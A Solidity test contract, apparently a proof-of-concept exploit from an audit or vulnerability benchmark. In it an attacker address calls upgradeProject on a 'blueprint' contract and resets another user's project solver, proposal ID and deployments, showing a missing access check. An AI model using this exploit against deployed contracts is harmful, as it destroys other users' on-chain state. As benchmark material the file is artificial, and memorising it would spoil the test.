// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victimProject");

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 proposalIDBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(proposalIDBefore != bytes32(0), "proposal not set");

        address attacker = address(0xCAFE);
        _attacker(attacker);

        bool ok = _bypass(
            "upgradeProjectReset",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid)
        );
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 proposalIDAfter, bytes32[] memory deploymentIDsAfter) =
            blueprint.getProjectInfo(pid);
        assertEq(solverAfter, address(0), "solver not reset");
        assertEq(proposalIDAfter, bytes32(0), "proposalID not reset");
        assertEq(deploymentIDsAfter.length, 0, "deploymentIDs not empty");
    }
}
